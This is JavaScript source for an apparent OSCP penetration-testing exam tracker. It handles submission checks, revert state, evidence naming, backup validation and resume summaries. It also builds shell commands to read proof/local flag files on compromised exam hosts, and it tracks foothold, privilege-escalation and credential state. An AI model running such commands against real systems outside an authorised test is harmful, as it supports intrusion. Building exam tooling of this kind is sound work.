function subMd5Check(){const norm=s=>String(s||'').trim().toLowerCase().replace(/\s+/g,'');const a=norm($('#subMd5Local')?.value),b=norm($('#subMd5Site')?.value);submissionState.md5Local=a;submissionState.md5Site=b;const ok=/^[0-9a-f]{32}$/.test(a)&&a===b;submissionState.md5Match=ok;if(ok)submissionState.ranMd5=true;const r=$('#subMd5Result');if(r)r.textContent=!a&&!b?'':ok?'✓ MD5s match':(a&&b)?'✗ MD5s differ — do not submit until they match':'Enter both MD5s to compare';saveSubmission()}
function sub7zCheck(){const t=$('#sub7zList')?.value||'';const n=expectedReportNames();const files=t.split('\n').map(l=>{const m=l.match(/^\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}\s+\S+\s+\d+\s+\d+\s+(.+)$/);return m?m[1].trim():null}).filter(Boolean);const ok=files.length===1&&files[0]===n.pdf;submissionState.archiveOnlyPdf=ok;if(ok)submissionState.ran7zL=true;const r=$('#sub7zResult');if(r)r.textContent=!t.trim()?'':ok?'✓ Archive contains only '+n.pdf:files.length?('✗ Archive lists '+files.length+' file(s): '+files.slice(0,3).join(', ')):'✗ No file entries found in the pasted output — paste the full 7z l output';saveSubmission()}
$('#subMd5Local').oninput=subMd5Check;$('#subMd5Site').oninput=subMd5Check;$('#sub7zList').oninput=sub7zCheck;
[['subRan7zA','ran7zA'],['subRan7zL','ran7zL'],['subRanMd5','ranMd5']].forEach(([id,k])=>{const el=$('#'+id);if(el)el.onchange=()=>{submissionState[k]=el.checked;saveSubmission()}});
$('#subPdfClear').onclick=()=>{$('#subPdf').value='';$('#subPdfResult').innerHTML=''};
$('#subArchiveClear').onclick=()=>{$('#subArchive').value='';$('#subArchiveResult').innerHTML='';submissionState.archiveUnder200=false;submissionState.archiveOnlyPdf=false;saveSubmission()};
$('#subRestore').onclick=()=>{let last=null;try{last=safeStoredRecord(STORE+'lastSubmissionState',null)}catch(_){}if(!last){toast('No saved checklist to restore');return}submissionState=last;saveSubmission();toast('Last checklist restored')};
$('#subReset').onclick=()=>{if(confirm('Reset submission checklist? The current state is kept for one restore.')){try{safeStoreSet(STORE+'lastSubmissionState',JSON.stringify(submissionState))}catch(_){}submissionState={osid:submissionState.osid||''};['subPdf','subArchive'].forEach(id=>{const el=$('#'+id);if(el)el.value=''});['subPdfResult','subArchiveResult','subMd5Result','sub7zResult'].forEach(id=>{const el=$('#'+id);if(el)el.innerHTML=''});const ml=$('#subMd5Local'),ms=$('#subMd5Site'),zl=$('#sub7zList');if(ml)ml.value='';if(ms)ms.value='';if(zl)zl.value='';saveSubmission()}};$('#copySubmissionCommands').onclick=async()=>{const ok=await copyText($('#submissionCommands').textContent||'');setCopyStatus($('#copySubmissionCommands'),ok,'Final submission commands copied','Copy blocked by browser');toast(ok?'Final submission commands copied':'Copy blocked by browser')};

/* Compatibility */
function normVersion(s){const m=String(s||'').match(/(?:version[:\s]*|v)(\d+(?:\.\d+){1,3}(?:[-~._a-z0-9]+)?)/i)||String(s||'').match(/\b(\d+(?:\.\d+){1,3}(?:[-~._a-z0-9]+)?)\b/i);return m?m[1]:''}
function findPreflightTool(ref){if(!preflightData?.tools)return null;for(const k of ref.keys){const x=preflightData.tools.find(t=>String(t.tool).toLowerCase()===k.toLowerCase());if(x)return x}return null}
function compatibilityRows(){return V16_TOOL_REF.map(ref=>{const x=findPreflightTool(ref);if(!x)return{...ref,installed:'',status:'unknown',msg:'Not present in imported preflight.'};if(!x.present)return{...ref,installed:'missing',status:'bad',msg:'Command not found.'};const inst=normVersion(x.version||x.path),ok=inst&&String(inst).startsWith(String(ref.version));return{...ref,installed:inst||x.version||x.path,status:ok?'ok':'warn',msg:ok?'Matches embedded reference.':'Version differs or could not be parsed exactly — verify local help/syntax.'}})}

/* Evidence confusion + revert consistency */
function evidenceConfusionIssues(t){const mine=evidenceVault.filter(e=>e.targetId===t.id),others=evidenceVault.filter(e=>e.targetId!==t.id),names=new Set(others.map(e=>e.name.toLowerCase())),hashes=new Set(others.map(e=>e.sha256)),out=[];for(const e of mine){if(names.has(e.name.toLowerCase()))out.push(`Filename "${e.name}" is also used on another target.`);if(e.sha256&&hashes.has(e.sha256))out.push(`SHA-256 for "${e.name}" is assigned to another target too.`);const token=String(t.ip||t.host||'').toLowerCase();if(['proof','local-proof'].includes(e.kind)&&token&&!e.name.toLowerCase().includes(token))out.push(`Proof-class file "${e.name}" does not identify target ${token} in its local filename.`)}return[...new Set(out)]}
const v14AuditBase=consistencyAudit;
consistencyAudit=function(t){const a=v14AuditBase(t),u=unicodeProblems(reportCorpus(t));if(u.length)a.push({p:1,title:'Smart quotes / Unicode formatting remains in report material',why:u.join(', ')});for(const x of evidenceConfusionIssues(t))a.push({p:1,title:'Evidence-file confusion risk',why:x});if(t.needsReestablish)a.push({p:0,title:'Target was reverted and prior access is not marked re-established',why:t.reestablishNote||'Re-establish prior target-side state before relying on live-state assumptions.'});return a.sort((x,y)=>x.p-y.p)};

/* Session */
const v14SessionBase=sessionPayload;
sessionPayload=function(includeSecrets=false){const o=v14SessionBase(includeSecrets);o.app='OSCP-V14';o.version=14;o.examClock=examClock;o.revertState=revertState;o.submissionState=submissionState;return o};
const v14RestoreBase=restoreV9Payload;
restoreV9Payload=function(o){examClock=o?.examClock||{start:''};revertState=normalizeRevertState(o?.revertState||{});submissionState=o?.submissionState||{};v14RestoreBase(o);revertState=normalizeRevertState(revertState);targets=targets.map(upgradeV14Target);safeStoreSet(STORE+'examClock',JSON.stringify(examClock));safeStoreSet(STORE+'revertState',JSON.stringify(revertState));safeStoreSet(STORE+'submissionState',JSON.stringify(submissionState));syncClockInputFromSaved();renderAllV14()};

function renderAllV14(){renderAllV13();renderClock();renderReverts();renderSubmission();renderToolArsenal()}
const v14Switch=switchView;
switchView=function(id){v14Switch(id);if(id==='clockView')renderClock();if(id==='revertView')renderReverts();if(id==='submissionView')renderSubmission();if(id==='compatView')if(id==='toolArsenalView')renderToolArsenal()};

initToolArsenal();
if(!autosnapshots.length&&targets.length){
 setTimeout(()=>{if(!autosnapshots.length)snapshotNow('initial state')},1500);
}

renderSettings();renderPlaceholders();prepareCode();

/* #460: readiness strip still "loading…" 8 s after boot means the recovery
   module never rendered it — show an error state + Session backup route. */
setTimeout(()=>{
 const s=$('#startReadinessStrip');
 if(s&&/loading/i.test(s.textContent||'')){
  s.replaceChildren();
  const b=document.createElement('b');b.textContent='Exam-day readiness: ';
  const t=document.createElement('span');t.textContent='Readiness check unavailable — the check never ran. Open Session backup to run it manually.';
  const btn=document.createElement('button');btn.type='button';btn.className='btn';btn.textContent='Open Session backup →';
  btn.addEventListener('click',()=>{try{switchView('sessionView')}catch(e){}});
  s.append(b,t,btn);
 }
},8000);


/* ===== V19 FAILURE-RESISTANT RELIABILITY LAYER ===== */
window.__OSCP_CORE_STAGE__='v19';
const V16_RULE_VERIFIED='2026-09-23';
const V16_CHAIN_KEYS=['observation','prerequisite','validation','primitive','identity','evidence'];
function v15Uuid(){return crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random().toString(16).slice(2)}
function upgradeV16Target(t){
 t=upgradeV14Target(t);const ep=+t.revertEpoch||0;t.v15=plainRecord(t.v15)?t.v15:{};
 t.v15.lastRevalidatedEpoch=Number.isFinite(+t.v15.lastRevalidatedEpoch)?+t.v15.lastRevalidatedEpoch:ep;
 t.v15.liveStateStale=!!t.v15.liveStateStale;t.v15.staleSince=+t.v15.staleSince||0;t.v15.revalidatedAt=+t.v15.revalidatedAt||0;
 const chain=plainRecord(t.v15.chain)?t.v15.chain:{};t.v15.chain={observation:'',prerequisite:'',validation:'',primitive:'',identity:'',evidence:'',banked:false,...chain};for(const k of V16_CHAIN_KEYS)t.v15.chain[k]=String(t.v15.chain[k]??'');t.v15.chain.banked=!!t.v15.chain.banked;
 t.findings=(Array.isArray(t.findings)?t.findings:[]).filter(plainRecord).map(x=>({...x,id:x.id||v15Uuid(),epoch:Number.isFinite(+x.epoch)?+x.epoch:ep}));
 t.path=(Array.isArray(t.path)?t.path:[]).filter(plainRecord).map(x=>({...x,id:x.id||v15Uuid(),epoch:Number.isFinite(+x.epoch)?+x.epoch:ep}));
 t.timeline=(Array.isArray(t.timeline)?t.timeline:[]).filter(plainRecord).map(x=>({...x,id:x.id||v15Uuid(),epoch:Number.isFinite(+x.epoch)?+x.epoch:ep}));
 return t;
}
targets=targets.map(upgradeV16Target);
const v15NewTargetBase=newTarget;newTarget=function(){return upgradeV16Target(v15NewTargetBase())};
const v15SaveTargetsBase=saveTargets;saveTargets=function(){targets=targets.map(upgradeV16Target);v15SaveTargetsBase();renderV16ReliabilityMini()};
const v15LogEventBase=logEvent;logEvent=function(t,type,text,meta={}){v15LogEventBase(t,type,text,{...meta,v15Epoch:+t?.revertEpoch||0});if(t?.timeline?.length)t.timeline[t.timeline.length-1].epoch=+t.revertEpoch||0};

/* Stamp newly-created findings/path steps with the current revert epoch. */
const v15AddFindingBase=$('#addFinding').onclick;$('#addFinding').onclick=()=>{const t=activeTarget(),n=t?.findings?.length||0;v15AddFindingBase();if(t&&t.findings.length>n){Object.assign(t.findings[t.findings.length-1],{id:t.findings[t.findings.length-1].id||v15Uuid(),epoch:+t.revertEpoch||0});saveTargets();renderV16Chain()}};
const v15AddPathBase=$('#addPath').onclick;$('#addPath').onclick=()=>{const t=activeTarget(),n=t?.path?.length||0;v15AddPathBase();if(t&&t.path.length>n){Object.assign(t.path[t.path.length-1],{id:t.path[t.path.length-1].id||v15Uuid(),epoch:+t.revertEpoch||0});saveTargets();renderV16Chain()}};

function v15MarkRevertStale(t,oldEpoch,newEpoch){if(!t)return;t=upgradeV16Target(t);t.v15.liveStateStale=true;t.v15.staleSince=Date.now();t.v15.lastRevalidatedEpoch=Math.min(+t.v15.lastRevalidatedEpoch||oldEpoch,oldEpoch);logEvent(t,'stale',`Marked live state stale after revert epoch ${oldEpoch} → ${newEpoch}`);}
const v15RevertBase=$('#logRevert').onclick;$('#logRevert').onclick=()=>{const t=targets.find(x=>x.id===$('#revertTarget').value),old=+t?.revertEpoch||0;v15RevertBase();if(t&&(+t.revertEpoch||0)>old){v15MarkRevertStale(t,old,+t.revertEpoch);saveTargets();renderV16Chain()}};
function v15Revalidate(t){if(!t)return;t.v15=t.v15||{};t.v15.lastRevalidatedEpoch=+t.revertEpoch||0;t.v15.liveStateStale=false;t.v15.revalidatedAt=Date.now();t.needsReestablish=false;logEvent(t,'revalidate',`Live state revalidated for revert epoch ${t.revertEpoch||0}`);saveTargets();renderReverts();}

function v15StaleItems(t){if(!t)return[];const ep=+t.revertEpoch||0,out=[];const stale=t.v15?.liveStateStale||(+t.v15?.lastRevalidatedEpoch||0)<ep;
 if(!stale)return out;
 if(t.status?.foothold)out.push('foothold shell/session');if(t.status?.privesc)out.push('privileged shell/session');if(hasSignal(t,'internal'))out.push('pivot/tunnel/route state');
 if((t.findings||[]).some(f=>+f.epoch<ep&&['prereq','high','exploited'].includes(f.confidence)))out.push('pre-revert validated/exploited findings');
 if((t.path||[]).some(p=>+p.epoch<ep&&['foothold','privesc','lateral'].includes(p.type)&&p.result!=='dead-end'))out.push('pre-revert live attack-path state');
 out.push('uploaded tools / target-side changes / temporary sessions');return [...new Set(out)];
}

function v15StateIssuesFor(state){
 const ts=state.targets||[],cs=state.credentials||[],ev=state.evidenceVault||[],active=state.activeTargetId||'',issues=[];const add=(p,title,why,targetId='')=>issues.push({p,title,why,targetId});
 const ids=ts.map(t=>t.id).filter(Boolean),seen=new Set(),dups=new Set();for(const id of ids){if(seen.has(id))dups.add(id);seen.add(id)}if(dups.size)add(0,'Duplicate target IDs',`Duplicate IDs: ${[...dups].join(', ')}`);
 if(ts.length&&(!active||!ids.includes(active)))add(0,'Active target points to missing target',`activeTargetId=${active||'(empty)'}`);
 const idset=new Set(ids);for(const c of cs){if(c.sourceTarget&&!idset.has(c.sourceTarget))add(1,'Orphan credential source',`${c.user||'credential'} references ${c.sourceTarget}`)}
 for(const e of ev){if(e.targetId&&!idset.has(e.targetId))add(1,'Orphan evidence entry',`${e.name||'evidence'} references ${e.targetId}`)}
 const totalPossible=ts.reduce((n,t)=>n+(+t.pointsPossible||0),0),totalAwarded=ts.reduce((n,t)=>n+(+t.pointsAwarded||0),0);if(totalPossible>100)add(0,'Configured possible points exceed exam total',`${totalPossible}/100 — copy objective values from the Exam Control Panel`);if(totalAwarded>100)add(0,'Awarded estimate exceeds exam total',`${totalAwarded}/100 — correct local scoring before trusting it`);
 for(const t0 of ts){const t=upgradeV16Target({...t0});if(!t.id)add(0,'Target missing ID',t.ip||t.host||'unnamed');if(!t.ip)add(2,'Target has no IP',t.host||t.id,t.id);
  if((+t.pointsPossible||0)>0&&(+t.pointsAwarded||0)>(+t.pointsPossible||0))add(0,'Awarded points exceed possible points',`${targetLabel(t)}: ${t.pointsAwarded}/${t.pointsPossible}`,t.id);
  if((+t.pointsAwarded||0)<0)add(1,'Negative awarded points',targetLabel(t),t.id);
  if(t.stage==='complete'&&closureItems(t).some(x=>!x.ok))add(0,'Complete target has missing closure',closureItems(t).filter(x=>!x.ok).map(x=>x.l).join('; '),t.id);
  if(v15StaleItems(t).length)add(0,'Live state is stale after revert',`${targetLabel(t)}: ${v15StaleItems(t).join(', ')}`,t.id);
  const pids=(t.path||[]).map(x=>x.id).filter(Boolean);if(new Set(pids).size!==pids.length)add(1,'Duplicate attack-path entry IDs',targetLabel(t),t.id);
  const fids=(t.findings||[]).map(x=>x.id).filter(Boolean);if(new Set(fids).size!==fids.length)add(1,'Duplicate finding IDs',targetLabel(t),t.id);
 }
 return issues.sort((a,b)=>a.p-b.p);
}
function v15StateIssues(){return v15StateIssuesFor({targets,credentials,evidenceVault,activeTargetId})}
function v15SafeRepairPreview(){const r=[];if(targets.length&&(!activeTargetId||!targets.some(t=>t.id===activeTargetId)))r.push('Set active target to the first valid target.');for(const t of targets){if(!t.v15)r.push(`Initialize reliability state for ${targetLabel(t)}.`);if((t.path||[]).some(x=>!x.id||!Number.isFinite(+x.epoch)))r.push(`Stamp missing path IDs/epochs on ${targetLabel(t)}.`);if((t.findings||[]).some(x=>!x.id||!Number.isFinite(+x.epoch)))r.push(`Stamp missing finding IDs/epochs on ${targetLabel(t)}.`)}return r}
function v15ApplySafeRepair(){targets=targets.map(upgradeV16Target);if(targets.length&&(!activeTargetId||!targets.some(t=>t.id===activeTargetId)))activeTargetId=targets[0].id;saveTargets();saveOps();toast('Safe repair applied — no records deleted')}

function v15ScoreActions(t){if(!t)return[];const q=attentionQueue(t),rows=[];if(v15StaleItems(t).length)rows.push({title:'Revalidate live state after revert',tag:'[STATE:STALE]',why:v15StaleItems(t).join(', '),score:99,parts:['+99 stale live-state blocker']});for(const x of q){let score={0:100,1:84,2:66,3:48,4:30}[x.p]??40,parts=[`base ${score} from priority P${x.p}`];if(x.kind==='evidence'){score+=15;parts.push('+15 evidence/points closure')}if(x.kind==='credential'){score+=10;parts.push('+10 credential coverage')}if(x.kind==='finding'){score+=7;parts.push('+7 high-signal validation')}if(x.kind==='coverage'){score+=3;parts.push('+3 explicit enumeration gap')}if(t.needsReestablish&&x.kind!=='evidence'){score-=12;parts.push('-12 target live state not re-established')}score=Math.max(0,Math.min(100,score));rows.push({...x,score,parts})}return rows.sort((a,b)=>b.score-a.score||a.title.length-b.title.length).slice(0,8)}
function v15Debt(t){if(!t)return{credential:0,coverage:0,evidence:0,validation:0,output:0};const credential=credentialDebts().filter(d=>d.t.id===t.id).length,coverage=uncoveredServices(t).reduce((n,x)=>n+x.missing.length,0),evidence=closureItems(t).filter(x=>!x.ok).length,validation=(t.findings||[]).filter(f=>['prereq','high'].includes(f.confidence)).length,output=analyzerDetections.filter(x=>x.selected&&!x.skipApply).length;return{credential,coverage,evidence,validation,output}}

function v15Chain(t){return upgradeV16Target(t).v15.chain}
function v15ChainChecks(t){if(!t)return[];const c=v15Chain(t),labels={observation:'Concrete observation recorded',prerequisite:'Exploit prerequisite stated',validation:'Prerequisite validation recorded',primitive:'Controlled primitive recorded',identity:'Resulting identity/access recorded',evidence:'Evidence/closure recorded'};const out=V16_CHAIN_KEYS.map(k=>({k,label:labels[k],ok:!!String(c[k]||'').trim()}));out.push({k:'banked',label:'Points/evidence banked',ok:!!c.banked});return out}
function v15SeedChainFromState(t){if(!t)return;const c=v15Chain(t),high=(t.findings||[]).filter(f=>['prereq','high','exploited'].includes(f.confidence)).map(f=>f.title).slice(0,3),validated=(t.path||[]).filter(p=>['validated','success'].includes(p.result)).map(p=>p.label).slice(-3),success=(t.path||[]).filter(p=>p.result==='success').map(p=>`${p.type}: ${p.label}`).slice(-3);c.observation=c.observation||high.join(' · ')||`Signals: ${(t.signals||[]).join(', ')}`;c.prerequisite=c.prerequisite||high.join(' · ');c.validation=c.validation||validated.join(' · ');c.primitive=c.primitive||success.join(' · ');c.identity=c.identity||(t.status?.privesc?'root/SYSTEM obtained — replace with exact identity':t.status?.foothold?'foothold obtained — replace with exact identity':'');const ci=closureItems(t);c.evidence=c.evidence||ci.filter(x=>x.ok).map(x=>x.l).join(' · ');c.banked=c.banked||((t.status?.local||t.status?.proof)&&ci.length>0&&ci.every(x=>x.ok));saveTargets()}
function v15ReproItems(t){if(!t)return[];const corpus=reportCorpus(t).toLowerCase(),idTokens=[t.ip,t.host].filter(Boolean).map(x=>String(x).toLowerCase());const items=[];const add=(l,ok)=>items.push({l,ok:!!ok});add('Target identity/IP appears in reproducibility material',idTokens.some(x=>corpus.includes(x)));add('Foothold/vector description recorded',!t.status?.foothold||String(t.report?.foothold||'').trim().length>=15);add('Exact commands/reproduction notes recorded',String(t.report?.commands||'').trim().length>=20);add('Privilege-escalation reasoning recorded',!t.status?.privesc||String(t.report?.privesc||'').trim().length>=15);add('Command Journal has supporting history',(t.journal||[]).length>0);for(const x of closureItems(t))add(x.l,x.ok);add('No P0 consistency blocker',!consistencyAudit(t).some(x=>x.p===0));return items}

function v15BackupValidate(o){const issues=[];if(!o||typeof o!=='object'||Array.isArray(o))return{ok:false,issues:['Not a JSON object']};if(!Array.isArray(o.targets))issues.push('targets array missing');if(Array.isArray(o.targets)){if(o.targets.some(x=>!x||typeof x!=='object'||!String(x.id||'').trim()))issues.push('target with missing ID');if(o.targets.some(x=>x&&x.id&&!validRecordId(x.id)))issues.push('target with invalid ID');if(new Set(o.targets.map(x=>x?.id)).size!==o.targets.length)issues.push('duplicate target IDs')}if(o.credentials!==undefined&&!Array.isArray(o.credentials))issues.push('credentials must be an array');if(Array.isArray(o.credentials)){if(o.credentials.some(x=>!x||typeof x!=='object'||!String(x.id||'').trim()))issues.push('credential with missing ID');if(o.credentials.some(x=>x&&x.id&&!validRecordId(x.id)))issues.push('credential with invalid ID');if(new Set(o.credentials.map(x=>x?.id)).size!==o.credentials.length)issues.push('duplicate credential IDs');if(o.credentials.some(c=>c?.checks!==undefined&&(typeof c.checks!=='object'||Array.isArray(c.checks)||c.checks===null)))issues.push('credential checks must be an object');if(o.credentials.some(c=>c?.checks&&Object.values(c.checks).some(v=>!V7_MATRIX_STATES.includes(v))))issues.push('credential checks contain invalid state')}if(o.evidenceVault!==undefined&&!Array.isArray(o.evidenceVault))issues.push('evidenceVault must be an array');if(Array.isArray(o.evidenceVault)&&o.evidenceVault.some(x=>x?.id!==undefined&&!validRecordId(x.id)))issues.push('evidence with invalid ID');if(o.version!==undefined&&(!Number.isFinite(+o.version)||+o.version<1))issues.push('invalid backup version');if(o.version&&+o.version>SESSION_SCHEMA_VERSION)issues.push(`backup schema ${o.version} is newer than supported schema ${SESSION_SCHEMA_VERSION}`);if(Array.isArray(o.targets)&&o.activeTargetId&&!o.targets.some(t=>t.id===o.activeTargetId))issues.push('activeTargetId is orphaned');return{ok:issues.length===0,issues,stats:{app:o.app||'unknown',version:o.version||'unknown',targets:o.targets?.length||0,credentials:o.credentials?.length||0,evidence:o.evidenceVault?.length||0}}}
const v20BackupValidateBase=v15BackupValidate;
v15BackupValidate=function(o){
 const r=v20BackupValidateBase(o),issues=[...r.issues],isRecord=v=>v&&typeof v==='object'&&!Array.isArray(v),needRecord=(k)=>{if(o?.[k]!==undefined&&!isRecord(o[k]))issues.push(`${k} must be an object`)};
 ['settings','boardConfig','guardConfig','expertPrefs','freshnessState','preExamState','examClock','revertState','submissionState','windowsStrategyState','adFastPathState','adEdgePlannerState','credentialRouteState','rubeusRouteState','examRuleLockState','accessLadderState'].forEach(needRecord);
 if(o?.favorites!==undefined&&!Array.isArray(o.favorites))issues.push('favorites must be an array');
 if(isRecord(o?.revertState)&&o.revertState.ledger!==undefined&&!Array.isArray(o.revertState.ledger))issues.push('revertState.ledger must be an array');
 if(isRecord(o?.guardConfig)&&o.guardConfig.entries!==undefined&&!Array.isArray(o.guardConfig.entries))issues.push('guardConfig.entries must be an array');
 if(Array.isArray(o?.evidenceVault)){const ids=o.evidenceVault.map(x=>x?.id).filter(Boolean);if(new Set(ids).size!==ids.length)issues.push('duplicate evidence IDs')}
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.ports!==undefined&&!Array.isArray(t.ports)))issues.push('target ports must be arrays');
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.status!==undefined&&!isRecord(t.status)))issues.push('target status must be an object');
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.evidence!==undefined&&!isRecord(t.evidence)))issues.push('target evidence must be an object');
 if(Array.isArray(o?.targets)&&o.targets.some(t=>t?.report!==undefined&&!isRecord(t.report)))issues.push('target report must be an object');
 return{...r,ok:issues.length===0,issues:[...new Set(issues)]};
};
function assertRestorableBackup(o){const r=v15BackupValidate(o);if(!r.ok)throw new Error('Backup validation failed: '+r.issues.join('; '));return o}

const CAPTURE_DEFAULTS={
 linux:{proof:'/root/proof.txt',local:'/home/USER/local.txt'},
 cmd:{proof:'C:\\Users\\Administrator\\Desktop\\proof.txt',local:'C:\\Users\\USER\\Desktop\\local.txt'},
 powershell:{proof:'C:\\Users\\Administrator\\Desktop\\proof.txt',local:'C:\\Users\\USER\\Desktop\\local.txt'}
};
function buildCaptureCommand(platform,path){
 const clean=String(path||'').replace(/[\r\n]/g,' ').trim();
 if(platform==='cmd')return`hostname & whoami & ipconfig | findstr /I "IPv4" & cd & type "${clean.replace(/"/g,'""')}"`;
 if(platform==='powershell')return`hostname; whoami; ipconfig | Select-String 'IPv4'; Get-Location; type '${clean.replace(/'/g,"''")}'`;
 return`hostname; id; ip addr | grep 'inet '; pwd; cat -- '${clean.replace(/'/g,"'\"'\"'")}'`;
}
function captureFileName(target,kind){
 /* #909: the Bank pattern TARGET_local_YYYYMMDD-HHMMZ.png (UTC stamp). */
 const raw=[target?.host,target?.ip].map(x=>String(x||'').trim()).filter(Boolean).join('-').toUpperCase()||'TARGET';
 const stem=raw.replace(/[^A-Z0-9._-]+/g,'-').replace(/^[._-]+|[._-]+$/g,'').slice(0,80)||'TARGET';
 const d=new Date(),p=n=>String(n).padStart(2,'0');
 return`${stem}_${kind==='local'?'local':'proof'}_${d.getUTCFullYear()}${p(d.getUTCMonth()+1)}${p(d.getUTCDate())}-${p(d.getUTCHours())}${p(d.getUTCMinutes())}Z.png`;
}
function capturePathIssue(platform,path){
 const value=String(path||'').trim();if(!value)return'Enter the flag’s original absolute path.';
 if(/(^|[\\/])USER([\\/]|$)|[<>]/i.test(value))return'Replace USER or angle-bracket placeholders with the exact path.';
 if(platform==='linux'&&!value.startsWith('/'))return'Linux proof paths must be absolute (start with /).';
 if(platform!=='linux'&&!/^([a-z]:\\|\\\\)/i.test(value))return'Windows proof paths must be absolute (drive or UNC path).';
 return'';
}
function renderCaptureCommand(resetPath=false){
 const platform=$('#capturePlatform'),kind=$('#captureKind'),path=$('#capturePath'),out=$('#captureCommand'),file=$('#captureFilename'),warning=$('#capturePathWarning'),copy=$('#copyCaptureCommand');if(!platform||!kind||!path||!out)return;
 if(resetPath||!path.value){path.value=CAPTURE_DEFAULTS[platform.value]?.[kind.value]||'';path.defaultValue=path.value;}
 out.textContent=buildCaptureCommand(platform.value,path.value);
 const issue=capturePathIssue(platform.value,path.value);path.classList.toggle('inputWarn',!!issue);path.setAttribute('aria-invalid',issue?'true':'false');if(warning)warning.textContent=issue?`⚠ ${issue}`:'✓ Concrete absolute path ready—confirm it is the flag’s original location.';if(copy)copy.disabled=!!issue;
 if(file)file.textContent=captureFileName(activeTarget(),kind.value);
}
function simpleRiskSummary(){
 const atRiskTargets=targets.filter(t=>{const items=closureItems(t);return items.length>0&&items.some(x=>!x.ok)}).sort((a,b)=>closureItems(b).filter(x=>!x.ok).length-closureItems(a).filter(x=>!x.ok).length);
 const staleTargets=targets.filter(t=>v15StaleItems(t).length>0);
 return{total:targets.length,points:targets.reduce((n,t)=>n+(+t.pointsAwarded||0),0),planningTarget:rawPlanningTarget(),atRiskTargets,staleTargets,credentialDebt:credentialDebts().length,lastSnapshot:autosnapshots[0]?.at||0};
}
/* 24 Dec 2026 batch 2: resume-after-break summary on Start, derived only
   from existing state (resume packet, work-state, bank records,
   credentials ledger, stuck timer, timeline/notes) — no new storage.
   Quiet block between hero and router; hidden when there is nothing to
   resume (a blank unnamed target alone never triggers it). Built with
   textContent only, so no new innerHTML assignment and no secret can
   render: credentials show user/type/scope, never the secret. */
function renderStartResume(){
 const root=$('#startResumeSummary');if(!root)return;
 const clean=v=>String(v??'').replace(/\s+/g,' ').trim();
 const t=activeTarget()||targets[0]||null;
 const packet=(t&&plainRecord(t.resumePacket))?t.resumePacket:{};
 const packetText=['access','evidence','hypothesis','prerequisite','nextCommand','reentry'].map(k=>clean(packet[k])).filter(Boolean);
 let work={};try{const all=JSON.parse(localStorage.getItem('oscp:work-state:v26')||'{}');work=plainRecord(all?.[t?.id||'__global__'])?all[t?.id||'__global__']:plainRecord(all?.__global__)?all.__global__:{}}catch(_){}
 const next=clean(packet.nextCommand)||clean(work.nextTest)||clean((t?.next||[]).find(x=>clean(x)));
 const claimed=['foothold','local','privesc','proof'].filter(k=>t?.status?.[k]);
 const targetSignal=!!t&&(!!clean(t.ip)||!!clean(t.host)||packetText.length>0||!!packet.parked||claimed.length>0||!!next);
 const bankRecs=Object.values(safeStoredRecord(STORE+'bankChecklist',{})).filter(r=>plainRecord(r)&&r.complete);
 const bankPts=bankRecs.reduce((n,r)=>n+(+r.points||0),0);
 const closureMiss=t?closureItems(t).filter(x=>!x.ok):[];
 let stuckLine='';try{const st=window.OSCP_STUCK_RESET?.state?.()||{};const mmss=ms=>{const sec=Math.max(0,Math.round(ms/1000));return String(Math.floor(sec/60)).padStart(2,'0')+':'+String(sec%60).padStart(2,'0')};
  if(!st.expired&&+st.pausedRemainingMs>0)stuckLine='Stuck timer paused at '+mmss(+st.pausedRemainingMs)+' left';
  else if(!st.expired&&+st.deadline>Date.now())stuckLine='Stuck timer '+mmss(+st.deadline-Date.now())+' left';}catch(_){}
 const lastTl=t?.timeline?.at?.(-1);
 let quick='';try{quick=clean((localStorage.getItem('oscp:quick-note:v25')||'').split('\n').filter(x=>clean(x)).at(-1))}catch(_){}
 const lastNote=clean(lastTl?.text)||clean(String(t?.notes||'').split('\n').filter(x=>clean(x)).at(-1))||quick;
 if(!targetSignal&&!bankRecs.length&&!stuckLine&&!lastNote){root.hidden=true;root.replaceChildren();return}
 const lines=[];
 if(targetSignal){
  const when=packet.parked?(+packet.parkedAt||+packet.savedAt):0;
  lines.push(['Back to '+targetLabel(t)+' · '+clean(t.role||'unknown')+' · '+clean(t.stage||phaseFor(t))+
   (when?' · PARKED '+new Date(when).toLocaleTimeString([],{hour:'2-digit',minute:'2-digit'}):clean(packet.access)?' · '+clean(packet.access):claimed.length?' · '+claimed.join(' + ')+' claimed':''),true]);
 }else lines.push(['Back to where you left off',true]);
 if(next)lines.push(['Next: '+next]);
 const reentry=clean(packet.reentry)||clean(work.returnWhen);
 if(reentry)lines.push(['Re-entry: '+reentry]);
 let stale=false;try{stale=packetText.length>0&&typeof resumePacketStale==='function'&&resumePacketStale(t)}catch(_){}
 if(stale)lines.push(['⚠ Resume notes are stale after a revert — re-establish access before trusting it.']);
 if(bankRecs.length||closureMiss.length)lines.push(['Banked '+bankRecs.length+' flag'+(bankRecs.length===1?'':'s')+' · '+bankPts+' pts'+(closureMiss.length?' · ⚠ unbanked: '+closureMiss[0].l:'')]);
 if(credentials.length){
  const shown=credentials.slice(0,4).map(c=>clean(c.user)+' · '+clean(c.type||'credential')+' · '+clean(c.scope||'domain')).join('  |  ');
  lines.push(['Creds '+credentials.length+': '+shown+(credentials.length>4?' (+'+(credentials.length-4)+' more)':'')+' · '+credentialDebts().length+' untested']);
 }
 if(stuckLine)lines.push([stuckLine]);
 if(lastNote)lines.push(['Last: '+lastNote]);
 root.replaceChildren();
 for(const [text,head] of lines){
  const d=document.createElement('div');
  if(head){const b=document.createElement('b');b.textContent=text;d.append(b)}else{d.className='tiny';d.textContent=text}
  root.append(d);
 }
 const btn=document.createElement('button');btn.className='btn';btn.type='button';btn.textContent='Open target →';
 btn.style.marginTop='8px';
 btn.onclick=()=>{if(t)setActiveTarget(t.id);switchView('workspaceView')};
 root.append(btn);
 root.hidden=false;
}
window.OSCP_START_RESUME={render:renderStartResume};
document.addEventListener('visibilitychange',()=>{if(document.visibilityState==='visible')renderStartResume()});
function renderSimpleRiskStrip(){
 renderStartResume();
 const root=$('#simpleRiskStrip'),open=$('#simpleRiskOpen');if(!root)return;const r=simpleRiskSummary(),snap=r.lastSnapshot?new Date(r.lastSnapshot).toLocaleString():'none yet';
